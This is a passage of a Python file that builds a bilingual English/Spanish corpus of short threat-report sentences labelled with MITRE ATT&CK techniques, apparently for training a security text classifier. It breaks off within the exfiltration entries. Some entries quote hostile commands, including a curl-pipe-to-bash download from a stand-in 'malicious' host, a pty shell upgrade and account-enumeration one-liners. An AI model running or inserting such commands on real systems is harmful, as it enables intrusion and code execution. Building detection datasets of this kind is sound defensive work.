"""
Constructor del Corpus OSINT Bilingüe (Inglés / Español) Libre de Data Leakage
para Mapeo MITRE ATT&CK en Infraestructuras Universitarias (UNAP-CyberNLP v2.0).

Diferencia metodológica crítica respecto al prototipo inicial (v1.0):
- Prototipo inicial (v1.0): 24 oraciones base x 6 prefijos x 5 sufijos = 720 textos casi idénticos
  (generando fuga de datos entre train y test y un F1 artificial de 1.0000).
- Sistema final (v2.0): 240 reportes OSINT genuinamente distintos (30 por cada una de las 8 técnicas
  MITRE ATT&CK, sin duplicación por prefijos/sufijos), combinando fuentes en inglés
  (CISA, NVD, CERT) y español (CSIRT Perú / PeCERT, INCIBE-CERT, CSIRT-UNAP), más un
  conjunto independiente de prueba de estrés (32 casos ambiguos y fuera de distribución).
"""

from typing import List, Tuple
import pandas as pd


def construir_corpus_osint_u2() -> pd.DataFrame:
    """
    Construye el corpus principal de 240 reportes OSINT bilingües (EN/ES)
    completamente únicos y balanceados (30 reportes por técnica x 8 técnicas).
    """
    registros: List[Tuple[str, str, str, str]] = [
        # =====================================================================
        # 1. T1190 — Exploit Public-Facing Application (Initial Access, TA0001)
        # =====================================================================
        ("CISA-AA24", "EN", "T1190", "<p>Adversaries exploit unauthenticated remote code execution CVE-2024-38477 in Apache HTTP Server 2.4 mod_proxy over port 443 to compromise public institutional web portals.</p>"),
        ("NVD-CVE", "EN", "T1190", "SQL injection flaw in the public student enrollment login endpoint allows remote attackers to dump database tables via crafted HTTP POST payloads on port 8080."),
        ("CERT-Adv", "EN", "T1190", "Path traversal vulnerability CVE-2024-21762 in an Internet-facing SSL VPN web gateway permits reading /etc/passwd and dropping webshells in /var/www/html."),
        ("OSINT-Feed", "EN", "T1190", "Critical insecure deserialization in a public-facing Java web portal enables unauthenticated attackers to achieve initial foothold over HTTPS."),
        ("CISA-KEV", "EN", "T1190", "Active exploitation of CVE-2024-4577 PHP-CGI argument injection on public Apache web servers exposes university landing pages to remote takeover."),
        ("NVD-Report", "EN", "T1190", "Server-side template injection (SSTI) in an exposed Moodle plugin lets external actors upload malicious PHP webshells without prior credentials."),
        ("CERT-CC", "EN", "T1190", "Heap buffer overflow in a DMZ reverse proxy Nginx module triggered by malformed HTTP/2 headers grants remote code execution from the internet."),
        ("ThreatPost", "EN", "T1190", "Unrestricted file upload vulnerability in the public thesis repository web application allows uploading rogue JSP shells to /var/www/uploads."),
        ("CISA-Alert", "EN", "T1190", "Attackers scan university subnets for unpatched Confluence instances vulnerable to OGNL injection CVE-2023-22515 to create administrative web accounts."),
        ("NVD-CVE", "EN", "T1190", "XML External Entity (XXE) injection in the public admissions REST API exposes internal configuration files and cloud metadata credentials."),
        ("OSINT-Blog", "EN", "T1190", "Authentication bypass CVE-2024-3400 in perimeter firewall web management interface exploited in the wild to gain initial network access."),
        ("CERT-EU", "EN", "T1190", "Remote file inclusion (RFI) flaw in legacy PHP academic inquiry forms enables external adversaries to execute remote payloads on port 80."),
        ("NVD-Feed", "EN", "T1190", "Cross-site request forgery chained with SQLi in an exposed WordPress faculty site allows unauthenticated creation of rogue administrator plugins."),
        ("CISA-Bull", "EN", "T1190", "Exploitation of Apache Struts multipart parser vulnerability in public-facing enrollment middleware permits immediate remote server compromise."),
        ("OSINT-CTI", "EN", "T1190", "Server-Side Request Forgery (SSRF) on the public library search API allows remote probing of internal DMZ microservices and backend hosts."),
        ("CERT-Adv", "EN", "T1190", "Directory traversal in /cgi-bin/ endpoints of outward-facing HTTP appliances lets remote adversaries bypass web access controls."),
        ("NVD-CVE", "EN", "T1190", "Pre-authentication command injection in an internet-exposed load balancer web console CVE-2024-27198 gives attackers initial foothold."),
        ("CISA-AA25", "EN", "T1190", "Zero-day vulnerability in public MOVEit-style institutional file transfer web portal exploited via SQL injection to deploy web shells."),
        ("PeCERT-PE", "ES", "T1190", "Se detecta explotación activa de inyección SQL en el formulario público del portal web universitario sobre puerto 443 permitiendo acceso inicial sin autenticación."),
        ("INCIBE-CERT", "ES", "T1190", "Vulnerabilidad crítica de ejecución remota de código CVE-2024-4577 en módulos PHP expuestos en servidores Apache de instituciones educativas."),
        ("CSIRT-UNAP", "ES", "T1190", "Falla de path traversal en el servicio web público de trámites documentarios permite leer archivos del servidor y cargar una webshell en /var/www/html/uploads."),
        ("PeCERT-PE", "ES", "T1190", "Desbordamiento de búfer en el proxy inverso perimetral expuesto a Internet posibilita el compromiso remoto de la zona DMZ universitaria."),
        ("INCIBE-CERT", "ES", "T1190", "Deserialización insegura en API pública de consulta de notas expuesta en puerto 8080 facilita la entrada inicial de atacantes externos."),
        ("CSIRT-Amer", "ES", "T1190", "Explotación masiva de CVE-2023-25690 en aplicaciones web Apache expuestas permite eludir reglas del WAF e inyectar peticiones HTTP manipuladas."),
        ("PeCERT-PE", "ES", "T1190", "Vulnerabilidad de carga irrestricta de archivos en portal CMS institucional permite subir scripts maliciosos accesibles públicamente vía HTTPS."),
        ("CSIRT-UNAP", "ES", "T1190", "Falla de inclusión remota de archivos en el sistema web heredado de biblioteca expone el servidor perimetral a toma de control externa."),
        ("INCIBE-CERT", "ES", "T1190", "Inyección XXE y SSRF en pasarela web pública de admisión universitaria revela archivos de configuración de base de datos sin credenciales previas."),
        ("PeCERT-PE", "ES", "T1190", "Bypass de autenticación en la interfaz web administrativa del firewall perimetral expuesto a Internet fue explotado para obtener acceso inicial."),
        ("CSIRT-Amer", "ES", "T1190", "Alerta crítica por vulnerabilidad pre-autenticación en servidores Moodle públicos desactualizados explotada mediante peticiones POST malformadas."),
        ("CSIRT-UNAP", "ES", "T1190", "Explotación de plantilla del lado del servidor (SSTI) en portal web público de posgrado habilita acceso inicial remoto en la DMZ."),

        # =====================================================================
        # 2. T1059 — Command and Scripting Interpreter (Execution, TA0002)
        # =====================================================================
        ("CISA-AA25", "EN", "T1059", "<html>Attackers run Base64-encoded PowerShell commands with -ExecutionPolicy Bypass and -WindowStyle Hidden to download stage-two beacons.</html>"),
        ("CERT-Notice", "EN", "T1059", "Malicious Office macro spawns cmd.exe and invokes python3 interpreter to fetch and execute memory-resident scripts from an external C2 host."),
        ("NVD-Analys", "EN", "T1059", "Post-compromise intrusion abuses /bin/bash and /bin/sh interpreters on Linux backend servers to spawn interactive reverse shells via /dev/tcp."),
        ("OSINT-Blog", "EN", "T1059", "Threat actor drops an obfuscated shell script in /tmp/payload.sh and executes it through sh to enumerate services and alter root cron jobs."),
        ("CISA-Report", "EN", "T1059", "WScript and CScript engines execute obfuscated VBScript and JScript droppers inside administrative workstations after initial infection."),
        ("CERT-Bull", "EN", "T1059", "Unauthorized Python scripts placed in /usr/local/bin/sync.py automate internal host discovery and invoke subprocess system commands."),
        ("ThreatIntel", "EN", "T1059", "Adversaries leverage PowerShell Invoke-Expression (IEX) and Net.WebClient DownloadString to execute fileless payloads directly in RAM."),
        ("OSINT-CTI", "EN", "T1059", "Compromised web daemon www-data spawns /bin/dash and perl one-liners to establish persistent reverse TCP shells on port 4444."),
        ("CISA-Adv", "EN", "T1059", "Batch script (.bat) launched through Windows command prompt disables local Defender exclusions and executes secondary binary loaders."),
        ("CERT-EU", "EN", "T1059", "Attackers abuse Node.js and Ruby runtime interpreters installed on developer servers to execute encoded command-line backdoors."),
        ("NVD-OSINT", "EN", "T1059", "PowerShell Script Block logs reveal heavily concatenated AMSI bypass routines followed by automated invocation of Invoke-Mimikatz."),
        ("OSINT-Sec", "EN", "T1059", "Shell command chaining using curl piped directly into bash (curl -s http://malicious/s.sh | bash) automates agent deployment on Moodle nodes."),
        ("CISA-Bull", "EN", "T1059", "Adversary triggers mshta.exe to evaluate remote HTA scripts that subsequently spawn PowerShell child processes without writing to disk."),
        ("CERT-Adv", "EN", "T1059", "AppleScript and Zsh interpreter abuse observed on compromised macOS research laptops to collect browser session cookies."),
        ("ThreatFeed", "EN", "T1059", "Malicious Lua and Awk command-line invocations executed by an intruder to bypass static binary allowlists on Linux compute clusters."),
        ("OSINT-Lab", "EN", "T1059", "Encoded PowerShell cradle executed via WMI invokes cmd.exe /c whoami && net user to map local domain accounts."),
        ("CISA-AA24", "EN", "T1059", "Threat actors deploy obfuscated Bash loop scripts inside /var/tmp/.cache to maintain reverse shell callbacks every five minutes."),
        ("CERT-CC", "EN", "T1059", "Interactive CLI execution via python3 -c 'import pty; pty.spawn(\"/bin/bash\")' upgrades a dumb shell into a full terminal session."),
        ("PeCERT-PE", "ES", "T1059", "Se detectó ejecución de comandos PowerShell ofuscados en Base64 con omisión de política de ejecución para descargar cargas secundarias en memoria."),
        ("INCIBE-CERT", "ES", "T1059", "Los atacantes abusan del intérprete Unix /bin/bash en servidores de aulas virtuales Linux para lanzar una reverse shell y modificar tareas cron."),
        ("CSIRT-UNAP", "ES", "T1059", "Macro maliciosa invoca cmd.exe y el intérprete python3 para ejecutar scripts no autorizados alojados en /tmp/payload.sh."),
        ("PeCERT-PE", "ES", "T1059", "Uso indebido de scripts VBScript y JScript mediante wscript.exe en estaciones administrativas para automatizar comandos del sistema."),
        ("INCIBE-CERT", "ES", "T1059", "Ejecución encadenada de curl canalizado directamente a bash descarga e instala agentes de control remoto sin dejar binarios persistentes."),
        ("CSIRT-Amer", "ES", "T1059", "Actividad post-compromiso involucra scripts por lotes (.bat) y comandos PowerShell Invoke-Expression para evadir controles locales."),
        ("PeCERT-PE", "ES", "T1059", "El proceso del servidor académico generó procesos hijos de /bin/sh ejecutando comandos de reconocimiento interno y scripts en Perl."),
        ("CSIRT-UNAP", "ES", "T1059", "Script en Python no autorizado en /usr/local/bin ejecuta llamadas al sistema operativo mediante subprocess para automatizar tareas maliciosas."),
        ("INCIBE-CERT", "ES", "T1059", "Intrusos emplean mshta.exe y PowerShell oculto (-WindowStyle Hidden) para interpretar código remoto en memoria RAM."),
        ("PeCERT-PE", "ES", "T1059", "Los registros de auditoría muestran comandos cmd.exe /c concatenados para desactivar protecciones y lanzar intérpretes de scripts."),
        ("CSIRT-Amer", "ES", "T1059", "Adversarios utilizan líneas de comando en Zsh y Python interactivo (pty.spawn) para obtener una consola completa en el servidor comprometido."),
        ("CSIRT-UNAP", "ES", "T1059", "Se identificó un script Bash ofuscado en el servidor backend académico que programa ejecuciones periódicas de shells inversas."),

        # =====================================================================
        # 3. T1566 — Phishing (Initial Access, TA0001)
        # =====================================================================
        ("CERT-Edu", "EN", "T1566", "<p>Targeted spearphishing campaign sends university faculty fraudulent emails with malicious links mimicking the institutional Single Sign-On portal.</p>"),
        ("CISA-Phish", "EN", "T1566", "Threat actors distribute deceptive emails containing HTML smuggling attachments designed to harvest Outlook and academic email credentials."),
        ("OSINT-Mail", "EN", "T1566", "Phishing wave uses urgent semester enrollment suspension notices and lookalike sender domains to trick students into clicking malicious URLs."),
        ("CERT-Adv", "EN", "T1566", "Adversary-in-the-Middle (AiTM) spearphishing links redirect academic staff to cloned Microsoft 365 login pages that steal MFA session cookies."),
        ("CISA-Bull", "EN", "T1566", "Social engineering emails deliver weaponized PDF attachments with embedded QR codes (quishing) leading to credential harvesting web forms."),
        ("NVD-OSINT", "EN", "T1566", "Mass phishing operation impersonates the university IT helpdesk requesting immediate password verification through an external spoofed portal."),
        ("ThreatFeed", "EN", "T1566", "Spearphishing messages with ZIP archives containing ISO and LNK files target university finance staff posing as vendor invoices."),
        ("OSINT-Sec", "EN", "T1566", "Compromised alumni email accounts are abused to send internal phishing links promising research grant funding forms to faculty members."),
        ("CERT-EU", "EN", "T1566", "Deceptive emails masquerading as library journal subscription renewals lure researchers into entering institutional credentials on fake domains."),
        ("CISA-AA24", "EN", "T1566", "Attackers craft tailored spearphishing lures referencing real dean names and academic calendars to deliver macro-enabled Word documents."),
        ("OSINT-CTI", "EN", "T1566", "Spoofed HR payroll update emails containing malicious OneNote attachments observed targeting administrative employees across universities."),
        ("CERT-CC", "EN", "T1566", "Phishing kit hosted on abused cloud storage mimics the university intranet login page to capture student usernames and passwords."),
        ("ThreatPost", "EN", "T1566", "Callback phishing emails claim an unauthorized software charge and urge staff to call a fraudulent support number or open a remote tool link."),
        ("OSINT-Mail", "EN", "T1566", "Typosquatted domain unap-edu-pe[.]com sends urgent mailbox quota exceeded alerts to steal webmail logins from professors."),
        ("CISA-Adv", "EN", "T1566", "Spearphishing via collaboration services sends malicious Google Docs sharing invitations leading to OAuth consent phishing apps."),
        ("CERT-Edu", "EN", "T1566", "Fraudulent scholarship award emails attach password-protected DOCX files designed to bypass email gateway antivirus inspection."),
        ("OSINT-Lab", "EN", "T1566", "Business Email Compromise (BEC) lures spoof rectorate signatures asking accounting personnel to validate bank transfers via a fake link."),
        ("NVD-Sec", "EN", "T1566", "Phishing emails exploit open redirects on legitimate educational websites to disguise credential harvesting landing pages."),
        ("PeCERT-PE", "ES", "T1566", "Campaña de spearphishing dirigida a docentes y estudiantes envía correos fraudulentos con enlaces maliciosos que imitan el portal de matrícula."),
        ("INCIBE-CERT", "ES", "T1566", "Correos engañosos con adjuntos HTML maliciosos suplantan al soporte técnico universitario para recolectar credenciales de correo institucional."),
        ("CSIRT-UNAP", "ES", "T1566", "Se reporta ola de phishing usando avisos urgentes de suspensión de cuenta académica y dominios falsificados para engañar a los usuarios."),
        ("PeCERT-PE", "ES", "T1566", "Mensajes de ingeniería social adjuntan documentos PDF con códigos QR fraudulentos que redirigen a páginas clonadas de inicio de sesión SSO."),
        ("INCIBE-CERT", "ES", "T1566", "Atacantes distribuyen facturas falsas en archivos ZIP adjuntos por correo electrónico dirigidas a la oficina administrativa universitaria."),
        ("CSIRT-Amer", "ES", "T1566", "Campaña de phishing AiTM captura contraseñas y cookies de sesión MFA mediante páginas web falsificadas idénticas a la intranet docente."),
        ("PeCERT-PE", "ES", "T1566", "Correos suplantando la mesa de ayuda TI solicitan restablecer la contraseña institucional mediante un formulario externo fraudulento."),
        ("CSIRT-UNAP", "ES", "T1566", "Dominio similar al institucional envía falsas alertas de buzón lleno para robar claves de acceso de estudiantes y administrativos."),
        ("INCIBE-CERT", "ES", "T1566", "Correos electrónicos de suplantación de becas académicas contienen documentos Word adjuntos diseñados para comprometer estaciones de trabajo."),
        ("PeCERT-PE", "ES", "T1566", "Ataque de compromiso de correo corporativo (BEC) suplanta a autoridades universitarias solicitando abrir un enlace malicioso de aprobación."),
        ("CSIRT-Amer", "ES", "T1566", "Enlace de spearphishing enviado por correo electrónico engaña a investigadores para otorgar permisos OAuth a una aplicación maliciosa."),
        ("CSIRT-UNAP", "ES", "T1566", "Se detectaron correos de ingeniería social con enlaces acortados que conducen a un sitio falso de recolección de credenciales universitarias."),

        # =====================================================================
        # 4. T1110 — Brute Force (Credential Access, TA0006)
        # =====================================================================
        ("OSINT-Net", "EN", "T1110", "<div>High-volume automated password guessing and brute force attacks detected against OpenSSH daemon on port 22 and RDP on port 3389.</div>"),
        ("CISA-Auth", "EN", "T1110", "Adversaries conduct low-and-slow password spraying against institutional VPN concentrators and LDAP authentication gateways using seasonal passwords."),
        ("CERT-Sec", "EN", "T1110", "Distributed botnet executes dictionary attacks against /wp-login.php and administrative SSH endpoints across campus laboratory subnets."),
        ("NVD-SecRep", "EN", "T1110", "Repeated failed authentication events (Event ID 4625) indicate automated credential stuffing targeting Active Directory student accounts."),
        ("OSINT-FW", "EN", "T1110", "Password spraying activity observed across hundreds of faculty Office 365 accounts trying common passwords over HTTPS port 443."),
        ("CERT-Alert", "EN", "T1110", "Automated Hydra and Medusa brute force tools attempt thousands of username and password combinations per minute against SSH servers."),
        ("CISA-AA24", "EN", "T1110", "Credential stuffing campaign replays leaked username-password pairs from public breach dumps against the university webmail IMAP endpoint."),
        ("OSINT-CTI", "EN", "T1110", "Attackers perform offline password cracking using Hashcat against captured NTLMv2 hashes obtained from campus network segments."),
        ("CERT-EU", "EN", "T1110", "Continuous brute force login bursts originating from Tor exit nodes target the FTP and SFTP research file servers on ports 21 and 22."),
        ("ThreatFeed", "EN", "T1110", "Automated script tests default administrative credentials across exposed phpMyAdmin and Tomcat Manager login portals."),
        ("OSINT-SOC", "EN", "T1110", "Distributed residential proxy botnet rotates IPs every three attempts to evade account lockout thresholds during VPN password spraying."),
        ("NVD-OSINT", "EN", "T1110", "Massive invalid login spike against Kerberos pre-authentication endpoints reveals automated brute force enumeration of valid campus users."),
        ("CISA-Bull", "EN", "T1110", "Adversaries run automated dictionary guessing against exposed PostgreSQL and MySQL database ports 5432 and 3306 in faculty labs."),
        ("CERT-CC", "EN", "T1110", "Multi-threaded SSH brute force scanner probes root and admin accounts across university public IPv4 blocks every night."),
        ("OSINT-Blog", "EN", "T1110", "Credential stuffing attacks target the online library proxy login page using leaked academic email lists to harvest journal access."),
        ("ThreatPost", "EN", "T1110", "Brute force attack against SMTP AUTH submission port 587 attempts to hijack institutional email accounts for spam distribution."),
        ("CERT-Adv", "EN", "T1110", "Password guessing tool cycles through top 10,000 common passwords against exposed Remote Desktop Gateway services."),
        ("OSINT-Lab", "EN", "T1110", "Burst of 14,000 failed PAM authentication logs in ten minutes confirms automated SSH dictionary attack on laboratory compute nodes."),
        ("PeCERT-PE", "ES", "T1110", "Se detectaron ataques automatizados de fuerza bruta y adivinación de contraseñas contra el servicio SSH en puerto 22 y RDP en puerto 3389."),
        ("INCIBE-CERT", "ES", "T1110", "Actividad de password spraying dirigida a concentradores VPN y servicios LDAP institucionales probando contraseñas comunes en cientos de cuentas."),
        ("CSIRT-UNAP", "ES", "T1110", "Una botnet distribuida ejecuta ataques de diccionario contra /wp-login.php y servidores de laboratorios de facultades."),
        ("PeCERT-PE", "ES", "T1110", "Múltiples intentos fallidos consecutivos de inicio de sesión revelan credential stuffing con bases de datos filtradas contra el correo institucional."),
        ("INCIBE-CERT", "ES", "T1110", "Herramienta automatizada de fuerza bruta SSH prueba miles de combinaciones de usuario y clave por minuto sobre puertos administrativos."),
        ("CSIRT-Amer", "ES", "T1110", "Ráfaga masiva de eventos de autenticación fallida en Active Directory indica escaneo de contraseñas débiles en cuentas estudiantiles."),
        ("PeCERT-PE", "ES", "T1110", "Atacantes prueban credenciales por defecto mediante ataques de diccionario contra interfaces phpMyAdmin y bases de datos expuestas."),
        ("CSIRT-UNAP", "ES", "T1110", "Se registró password spraying distribuido desde múltiples direcciones IP para evadir el bloqueo de cuentas en el portal de autenticación."),
        ("INCIBE-CERT", "ES", "T1110", "Intentos repetitivos de acceso fallido contra el servicio SMTP AUTH puerto 587 buscan comprometer buzones por fuerza bruta."),
        ("PeCERT-PE", "ES", "T1110", "Ataque de fuerza bruta sobre el servicio Remote Desktop Gateway genera miles de alertas de bloqueo de cuentas administrativas."),
        ("CSIRT-Amer", "ES", "T1110", "Descifrado de contraseñas por diccionario y prueba sistemática de claves comunes sobre cuentas docentes de la plataforma virtual."),
        ("CSIRT-UNAP", "ES", "T1110", "Los logs de autenticación PAM reportan más de diez mil fallos de contraseña en pocos minutos contra el servidor SSH del laboratorio."),

        # =====================================================================
        # 5. T1068 — Exploitation for Privilege Escalation (TA0004)
        # =====================================================================
        ("CISA-KEV", "EN", "T1068", "Local privilege escalation vulnerability CVE-2024-1086 in Linux kernel netfilter nf_tables allows unprivileged users to gain root shell access."),
        ("NVD-CVE", "EN", "T1068", "Windows Common Log File System (CLFS) driver flaw CVE-2024-49138 exploited locally by attackers to elevate from standard user to NT AUTHORITY\\SYSTEM."),
        ("CERT-Adv", "EN", "T1068", "Adversaries exploit Dirty Pipe kernel vulnerability CVE-2022-0847 on unpatched Linux servers to overwrite read-only SUID binaries and become root."),
        ("OSINT-CTI", "EN", "T1068", "Local attacker leverages Polkit pkexec memory corruption (PwnKit CVE-2021-4034) on academic Ubuntu hosts to escalate to full root privileges."),
        ("CISA-AA24", "EN", "T1068", "Use-after-free bug in Windows Win32k kernel subsystem allows a low-privilege compromised process to execute code with SYSTEM privileges."),
        ("NVD-Report", "EN", "T1068", "Heap-based buffer overflow in sudo (Baron Samedit) enables any local unprivileged student shell account to achieve root elevation."),
        ("CERT-EU", "EN", "T1068", "Exploitation of a vulnerable signed kernel driver (BYOVD) allows post-compromise malware to escalate privileges and disable EDR telemetry."),
        ("ThreatFeed", "EN", "T1068", "Race condition in Linux OverlayFS module permits container escape and immediate root privilege escalation on university Docker hosts."),
        ("OSINT-Blog", "EN", "T1068", "Unquoted service path combined with Print Spooler local exploit (PrintNightmare) elevates a regular workstation account to SYSTEM."),
        ("CISA-Bull", "EN", "T1068", "Local privilege escalation in Windows Task Scheduler service allows authenticated low-level users to overwrite system DLLs and gain admin rights."),
        ("CERT-CC", "EN", "T1068", "Adversary compiles a local C exploit on a compromised Linux backend to trigger eBPF verifier bug and obtain root UID 0."),
        ("NVD-Feed", "EN", "T1068", "Privilege escalation flaw CVE-2024-30088 in Windows Kernel streaming service actively abused by threat groups to gain SYSTEM token."),
        ("OSINT-Sec", "EN", "T1068", "Misconfigured SUID binary and glibc dynamic loader vulnerability (Looney Tunables CVE-2023-4911) exploited to achieve local root access."),
        ("ThreatPost", "EN", "T1068", "Local attacker abuses vulnerable antivirus kernel driver IOCTL handler to read/write kernel memory and elevate process token to SYSTEM."),
        ("CISA-Adv", "EN", "T1068", "Active Directory Domain Controller local exploit (ZeroLogon / NoPac) allows a regular domain user to escalate directly to Domain Admin."),
        ("CERT-Lab", "EN", "T1068", "Containerized application breaks out of namespace isolation via runc vulnerability CVE-2024-21626 to gain root access on the host server."),
        ("OSINT-SOC", "EN", "T1068", "Potato-family local privilege escalation (GodPotato) exploits SeImpersonatePrivilege on IIS service accounts to obtain SYSTEM control."),
        ("NVD-Sec", "EN", "T1068", "Kernel integer overflow in macOS and Linux virtualization drivers permits unprivileged local processes to elevate to superuser."),
        ("PeCERT-PE", "ES", "T1068", "Vulnerabilidad de escalación local de privilegios CVE-2024-1086 en el kernel Linux netfilter permite a un usuario sin privilegios obtener acceso root."),
        ("INCIBE-CERT", "ES", "T1068", "Falla en el controlador CLFS de Windows Server permite a atacantes locales elevar sus permisos desde usuario estándar hasta NT AUTHORITY\\SYSTEM."),
        ("CSIRT-UNAP", "ES", "T1068", "Explotación local de vulnerabilidad en glibc (Looney Tunables) sobre servidores Ubuntu del centro de cómputo otorga privilegios de superusuario root."),
        ("PeCERT-PE", "ES", "T1068", "Error de corrupción de memoria en sudo y binarios SUID habilita escalación de privilegios locales en servidores Linux académicos."),
        ("INCIBE-CERT", "ES", "T1068", "Uso de controladores vulnerables firmados (BYOVD) permite elevar privilegios al nivel de núcleo y deshabilitar herramientas de seguridad."),
        ("CSIRT-Amer", "ES", "T1068", "Vulnerabilidad en el subsistema Win32k de Windows explotada tras acceso inicial para obtener tokens de administrador SYSTEM."),
        ("PeCERT-PE", "ES", "T1068", "Fallo en el módulo OverlayFS facilita el escape de contenedores Docker y la escalación inmediata a privilegios root en el host."),
        ("CSIRT-UNAP", "ES", "T1068", "Se detectó ejecución de exploit local tipo GodPotato abusando de SeImpersonatePrivilege para escalar de cuenta web a SYSTEM."),
        ("INCIBE-CERT", "ES", "T1068", "Vulnerabilidad local en Polkit pkexec permite a una cuenta estudiantil restringida adquirir control total del servidor Linux."),
        ("PeCERT-PE", "ES", "T1068", "Explotación de vulnerabilidad NoPac en Active Directory permite a un usuario de dominio ordinario escalar a Administrador de Dominio."),
        ("CSIRT-Amer", "ES", "T1068", "Compilación de exploit local en lenguaje C dentro de servidor vulnerado busca explotar falla del kernel para lograr UID 0."),
        ("CSIRT-UNAP", "ES", "T1068", "Alerta de escalación de privilegios locales en el controlador de dominio universitario mediante falla sin parchear del sistema operativo."),

        # =====================================================================
        # 6. T1021 — Remote Services / Lateral Movement (TA0008)
        # =====================================================================
        ("CISA-AA24", "EN", "T1021", "Adversaries pivot laterally across internal faculty VLANs using stolen administrator credentials over SMB port 445 and ADMIN$ shares."),
        ("CERT-Adv", "EN", "T1021", "Threat actors leverage PsExec and Impacket smbexec to move from a compromised lab workstation to the central academic database server."),
        ("OSINT-CTI", "EN", "T1021", "Unauthorized east-west Remote Desktop Protocol (RDP) connections on port 3389 observed between administrative PCs and backup hosts."),
        ("NVD-Analys", "EN", "T1021", "Attackers utilize Windows Remote Management (WinRM) on port 5985 with stolen NTLM hashes (Pass-the-Hash) to execute commands on remote servers."),
        ("CISA-Report", "EN", "T1021", "SSH agent forwarding and harvested private keys enable lateral pivoting from the web DMZ host into internal Linux research clusters."),
        ("CERT-EU", "EN", "T1021", "Intruders abuse Distributed Component Object Model (DCOM) and WMI remote calls to spread laterally across Active Directory member servers."),
        ("ThreatFeed", "EN", "T1021", "Lateral movement detected via RDP session hijacking using tscon.exe across multiple Windows terminal servers inside the campus network."),
        ("OSINT-SOC", "EN", "T1021", "Compromised service account authenticates via SMBv3 to IPC$ and C$ shares on 15 internal faculty hosts within two minutes."),
        ("CISA-Bull", "EN", "T1021", "Adversaries establish internal SSH SOCKS proxies (ssh -D) to tunnel lateral traffic from laboratory workstations to core financial servers."),
        ("CERT-CC", "EN", "T1021", "Attackers abuse VNC and TeamViewer remote administration services already installed on campus lab machines to traverse internal subnets."),
        ("OSINT-Blog", "EN", "T1021", "Kerberos Silver Ticket forged by intruders grants unauthorized remote access to internal CIFS file servers across the university domain."),
        ("ThreatPost", "EN", "T1021", "Evil-WinRM interactive sessions originating from a compromised IT support laptop connect laterally to domain controllers over port 5986."),
        ("CISA-AA25", "EN", "T1021", "Lateral transfer of malware binaries executed via SMB remote share mounting and remote service creation (sc.exe \\\\target create)."),
        ("NVD-Sec", "EN", "T1021", "Internal network telemetry reveals unusual RDP pivoting chains jumping through three consecutive Windows hosts inside the registrar VLAN."),
        ("CERT-Adv", "EN", "T1021", "Attackers reuse stolen SSH keys from ~/.ssh/id_rsa to log in laterally to internal Git repositories and Moodle database nodes."),
        ("OSINT-Lab", "EN", "T1021", "Remote execution via Impacket wmiexec.py and atexec.py facilitates stealthy lateral movement across Windows Server hosts."),
        ("CISA-Adv", "EN", "T1021", "Compromised domain admin token used to mount remote administrative shares and deploy reconnaissance tools across all faculty subnets."),
        ("OSINT-Net", "EN", "T1021", "Anomalous east-west traffic spike on TCP ports 445, 135, and 3389 confirms active lateral propagation inside the institutional LAN."),
        ("PeCERT-PE", "ES", "T1021", "Se detectó movimiento lateral entre VLAN internas de facultades empleando credenciales robadas mediante recursos compartidos SMB en puerto 445."),
        ("INCIBE-CERT", "ES", "T1021", "Los atacantes utilizan PsExec e Impacket smbexec para desplazarse desde una PC de laboratorio comprometida hacia el servidor central de base de datos."),
        ("CSIRT-UNAP", "ES", "T1021", "Conexiones internas anómalas de Escritorio Remoto (RDP puerto 3389) en sentido este-oeste indican pivoteo hacia servidores administrativos."),
        ("PeCERT-PE", "ES", "T1021", "Uso malicioso de WinRM en puerto 5985 mediante Pass-the-Hash para acceder lateralmente a múltiples servidores Windows del campus."),
        ("INCIBE-CERT", "ES", "T1021", "Reutilización de llaves privadas SSH encontradas en el servidor web permite pivoteo lateral hacia nodos internos de investigación."),
        ("CSIRT-Amer", "ES", "T1021", "Intrusos abusan de servicios remotos DCOM y WMI para propagarse lateralmente dentro del dominio Active Directory universitario."),
        ("PeCERT-PE", "ES", "T1021", "Creación de túneles proxy SOCKS vía SSH interno posibilita el acceso lateral desde la red estudiantil hacia servidores financieros."),
        ("CSIRT-UNAP", "ES", "T1021", "Cuenta de servicio comprometida monta recursos ADMIN$ y C$ en quince servidores internos de manera secuencial en dos minutos."),
        ("INCIBE-CERT", "ES", "T1021", "Abuso de herramientas legítimas de soporte remoto VNC y RDP secuestrado para desplazarse entre subredes internas de la institución."),
        ("PeCERT-PE", "ES", "T1021", "Sesiones interactivas de Evil-WinRM originadas en una estación administrativa se conectan lateralmente al controlador de dominio."),
        ("CSIRT-Amer", "ES", "T1021", "Tráfico interno anómalo en puertos 445 y 135 confirma desplazamiento lateral activo con credenciales válidas sustraídas."),
        ("CSIRT-UNAP", "ES", "T1021", "Se observó pivoteo por SSH interno utilizando llaves comprometidas desde la DMZ hacia el servidor de base de datos académica."),

        # =====================================================================
        # 7. T1041 — Exfiltration Over C2 Channel (Exfiltration, TA0010)
        # =====================================================================
        ("CISA-AA24", "EN", "T1041", "Adversaries compress student personal records and academic databases into encrypted RAR archives and exfiltrate 45 GB over an HTTPS C2 channel."),
        ("CERT-Adv", "EN", "T1041", "Threat actors abuse Rclone and MegaSync over encrypted TLS tunnels to stealthily upload stolen research repositories to external cloud storage."),
        ("OSINT-CTI", "EN", "T1041", "Covert DNS tunneling exfiltration detected as compromised database host sends thousands of high-entropy subdomain queries to an external C2 server."),
        ("NVD-Analys", "EN", "T1041", "Data theft malware stages SQL dumps of registrar grade tables in /tmp/dump.tar.gz before transferring them over an established C2 socket."),
        ("CISA-Report", "EN", "T1041", "Anomalous outbound data transfer spike of 18 GB during off-hours observed from the university ERP server to an unknown foreign IP via port 443."),
        ("CERT-EU", "EN", "T1041", "Exfiltration agent splits sensitive financial spreadsheets into small encrypted chunks and transmits them through HTTP POST requests to its C2."),
        ("ThreatFeed", "EN", "T1041", "Attackers leverage curl and scp over an existing reverse SSH tunnel to siphon confidential personnel files and payroll databases out of campus."),
        ("OSINT-SOC", "EN", "T1041", "Double-extortion group exfiltrates university intellectual property and student identity documents via custom encrypted C2 protocol prior to impact."),
        ("CISA-Bull", "EN", "T1041", "NetFlow telemetry flags sustained outbound traffic over non-standard port 8443 leaking compressed Active Directory and email archives."),
        ("CERT-CC", "EN", "T1041", "Malware exfiltrates harvested browser credentials, certificates, and research PDFs back to the command-and-control server via Telegram Bot API."),
        ("OSINT-Blog", "EN", "T1041", "ICMP tunneling utility observed secretly extracting database backup files packet by packet from an internal academic server."),
        ("ThreatPost", "EN", "T1041", "Unauthorized SFTP uploads from the repository server transfer gigabytes of unpublished scientific datasets to an offshore C2 drop zone."),
